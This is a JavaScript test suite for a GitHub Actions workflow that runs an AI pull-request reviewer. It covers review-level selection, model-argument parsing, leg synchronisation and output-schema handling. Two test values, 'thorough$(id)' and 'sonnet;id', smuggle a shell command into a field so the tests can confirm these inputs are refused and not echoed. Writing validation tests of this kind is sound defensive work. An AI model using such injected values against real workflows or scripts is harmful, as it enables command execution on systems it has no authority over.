test("an unknown CLAUDE_REVIEW_LEVEL runs standard with an ::error:: annotation that does not echo it", async () => {
  const outputs = await composeOutputs({
    ...NO_EXPLICIT,
    REVIEW_LEVEL_VARIABLE: "thorough$(id)",
  });
  assert.deepEqual(ran(outputs), ["opus", "high", "75"]);
  assert.deepEqual(outputs.errors, [
    "CLAUDE_REVIEW_LEVEL names no level; standard is used instead.",
  ]);
});

test("a review-level input that names no level still fails the compose step", async () => {
  await composeFails(
    { REVIEW_LEVEL_INPUT: "thorough" },
    /The review-level input names no level; the levels are quick, standard, deep\./u,
  );
  // Even beside a usable CLAUDE_REVIEW_LEVEL, and when the override that
  // would add it is malformed.
  await composeFails(
    { REVIEW_LEVEL_INPUT: "thorough", REVIEW_LEVEL_VARIABLE: "deep" },
    /names no level/u,
  );
  await composeFails(
    {
      REVIEW_LEVEL_INPUT: "thorough",
      REVIEW_LEVELS: '{"thorough":{"model":"opus"}}',
    },
    /CLAUDE_REVIEW_LEVELS level thorough is new, so it needs effort, max-turns\. The built-in levels are used instead\. The review-level input names no level/u,
  );
});

test("model-args with all three flags leaves the review-level input unread", async () => {
  const outputs = await composeOutputs({
    ...NO_EXPLICIT,
    REVIEW_LEVEL_INPUT: "thorough",
    MODEL_ARGS: "--model sonnet --max-turns 30 --effort high",
  });
  assert.deepEqual(ran(outputs), ["sonnet", "high", "30"]);
  assert.deepEqual(outputs.errors, []);
});

test("model-args with --model, --effort and --max-turns reads no level variable, even a malformed one", async () => {
  for (const [levels, variable] of [
    ["{not json", ""],
    ["[]", "thorough"],
    ['{"standard":{"effort":"extreme"}}', ""],
  ]) {
    const outputs = await composeOutputs({
      ...NO_EXPLICIT,
      REVIEW_LEVELS: levels,
      REVIEW_LEVEL_VARIABLE: variable,
      MODEL_ARGS: "--model sonnet --max-turns 30 --effort high",
    });
    assert.deepEqual(ran(outputs), ["sonnet", "high", "30"], levels);
    assert.deepEqual(outputs.errors, [], levels);
  }
  // Without one of them the variable is read, and reported.
  const partial = await composeOutputs({
    ...NO_EXPLICIT,
    REVIEW_LEVELS: "[]",
    MODEL_ARGS: "--model sonnet --max-turns 30",
  });
  assert.deepEqual(ran(partial), ["sonnet", "high", "30"]);
  assert.equal(partial.errors.length, 1);
});

test("a missing levels directory or an explicit value the launcher refuses fails the compose step", async () => {
  await composeFails({ LEVELS_DIR: "" }, /The review levels were not found/u);
  await composeFails(
    { MODEL: "sonnet;id" },
    /The model must be a model alias or ID/u,
  );
  await composeFails({ EFFORT: "extreme" }, /The effort must be/u);
  await composeFails({ MAX_TURNS: "0" }, /max-turns must be/u);
});

const modelLegs = require("./model-legs/pr-review-cli.cjs");
const { check: checkLegs } = require("./generate-model-legs.cjs");
const workflowText = fs.readFileSync(
  path.join(__dirname, "..", "workflows", "pr-review-cli.yml"),
  "utf8",
);

test("the subscription and fallback steps match those generated from review-key", () => {
  assert.deepEqual(
    checkLegs(workflowText, modelLegs),
    [],
    "Run: node .github/scripts/generate-model-legs.cjs",
  );
});

test("a Dependabot bump of one pin in every leg keeps the legs in sync", () => {
  const [pin] = workflowText.match(/actions\/checkout@[0-9a-f]{40}/u);
  assert.equal(workflowText.split(pin).length - 1, 3);
  const bumped = workflowText.replaceAll(
    pin,
    `actions/checkout@${"0".repeat(40)}`,
  );
  assert.deepEqual(checkLegs(bumped, modelLegs), []);
});

test("both lanes of one run may upload the key's markers: each upload overwrites", () => {
  const uploads = Object.values(workflow.jobs).flatMap((job) =>
    (job.steps ?? []).filter((s) =>
      /^Upload the key's (credit-stop|probing) marker$/u.test(s.name ?? ""),
    ),
  );
  assert.equal(uploads.length, 2);
  for (const upload of uploads) assert.equal(upload.with.overwrite, true);
});

test("every extracted review-leg composite declares every output pr-review-cli.yml reads from it", () => {
  const stepToAction = {
    scope: "$/.github/actions/resolve-review-scope",
    "full-diff": "$/.github/actions/build-review-diff",
    split: "$/.github/actions/generate-review-chunks",
    compose: "$/.github/actions/build-review-prompt",
    extract: "$/.github/actions/collect-review-result",
  };
  for (const [id, uses] of Object.entries(stepToAction)) {
    for (const job of [key, subscription, fallback]) {
      assert.equal(step(job, id).uses, uses, `${job.name} ${id}`);
    }
    const actionDir = path.join(
      __dirname,
      "..",
      uses.replace(/^\$\/\.github\//u, ""),
    );
    const metadata = parseWorkflow(
      fs.readFileSync(path.join(actionDir, "action.yml"), "utf8"),
    );
    const declared = new Set(Object.keys(metadata.outputs ?? {}));
    const referenced = new Set(
      [
        ...workflowText.matchAll(
          new RegExp(`steps\\.${id}\\.outputs\\.([a-z0-9_-]+)`, "gu"),
        ),
      ].map((m) => m[1]),
    );
    assert.ok(referenced.size > 0, `${id} has referenced outputs`);
    for (const output of referenced) {
      assert.ok(
        declared.has(output),
        `${uses}/action.yml must declare output '${output}'`,
      );
    }
  }
});

test("compose schema and extract support optional uncovered_rules without counting them as findings", async () => {
  const dir = makeTemporaryDirectory("pr-review-uncovered-");
  const outputs = {};
  await runActionStep(
    step(key, "compose"),
    {
      LANE: "code",
      MODEL: "sonnet",
      EFFORT: "high",
      MAX_TURNS: "30",
      MODEL_ARGS: "",
      LEVELS_DIR,
      CLI_VERSION: "latest",
      REPOSITORY: "o/r",
      PR_NUMBER: "7",
      HEAD_SHA: "a".repeat(40),
      HOLD_PATHS: "",
      RUNNER_TEMP: dir,
      CHUNKS: "1",
      MAX_CHUNKS: workflow.env.MAX_CHUNKS,
    },
    {
      core: {
        setOutput: (k, v) => {
          outputs[k] = v;
        },
        setFailed: (m) => {
          throw new Error(m);
        },
        warning: () => {},
        info: () => {},
      },
    },
  );
  const schema = JSON.parse(fs.readFileSync(outputs["schema-file"], "utf8"));
  assert.deepEqual(schema.properties.uncovered_rules, {
    type: "array",
    maxItems: 5,
    items: { type: "string", minLength: 1, maxLength: 300 },
  });
  assert.equal(schema.required.includes("uncovered_rules"), false);
  const prompt = fs.readFileSync(outputs["prompt-file"], "utf8");
  assert.match(prompt, /- uncovered_rules:/u);

  const runExtract = async (payload) => {
    const out = {};
    const structured = path.join(dir, "structured.json");
    const log = path.join(dir, "log.jsonl");
    const diff = path.join(dir, "pr.diff");
    fs.writeFileSync(structured, JSON.stringify(payload));
    fs.writeFileSync(
      log,
      `${JSON.stringify({ num_turns: 1, total_cost_usd: 0.1, duration_ms: 100, started_at: "2026-11-21T00:00:00Z", ended_at: "2026-11-21T00:00:01Z", models_used: {} })}\n`,
    );
    fs.writeFileSync(diff, "diff --git a/a.js b/a.js\n+x\n");
    const summary = { addRaw: () => summary, write: async () => {} };
    await runActionStep(
      step(key, "extract"),
      {
        STRUCTURED_FILE: structured,
        LOG_FILE: log,
        MODE_OK: "true",
        SCOPE: "whole",
        FULL_DIFF: "true",
        WHOLE_FILES: "1",
        SCOPE_DIFF: diff,
        SCOPE_BYTES: "26",
        CHUNKS: "1",
        MAX_CHUNKS: workflow.env.MAX_CHUNKS,
        READ_BUDGET: workflow.env.READ_BUDGET,
        MAX_CHUNK_FILES: workflow.env.MAX_CHUNK_FILES,
      },
      {
        core: {
          setOutput: (k, v) => {
            out[k] = v;
          },
          warning: () => {},
          info: () => {},
          summary,
        },
      },
    );
    return out;
  };

  const good = await runExtract({
    findings: 0,
    files_read: 1,
    summary: "Clean.",
    comments: [],
    uncovered_rules: [
      "Uncovered rule: Never leave <!-- hidden --> markers\nin rules",
      "Rule B",
      "Rule B",
    ],
  });
  assert.equal(good.verdict, "complete");
  const parsed = JSON.parse(good.review);
  assert.equal(parsed.findings, 0);
  assert.deepEqual(parsed.uncovered_rules, [
    "Never leave  markers in rules",
    "Rule B",
  ]);

  // Malformed uncovered_rules fails closed.
  const bad = await runExtract({
    findings: 0,
    files_read: 1,
    summary: "Clean.",
    comments: [],
    uncovered_rules: ["a", "b", "c", "d", "e", "f"],
  });
  assert.equal(bad.verdict, "the review's uncovered_rules is malformed");
  assert.equal(bad.review, undefined);
});
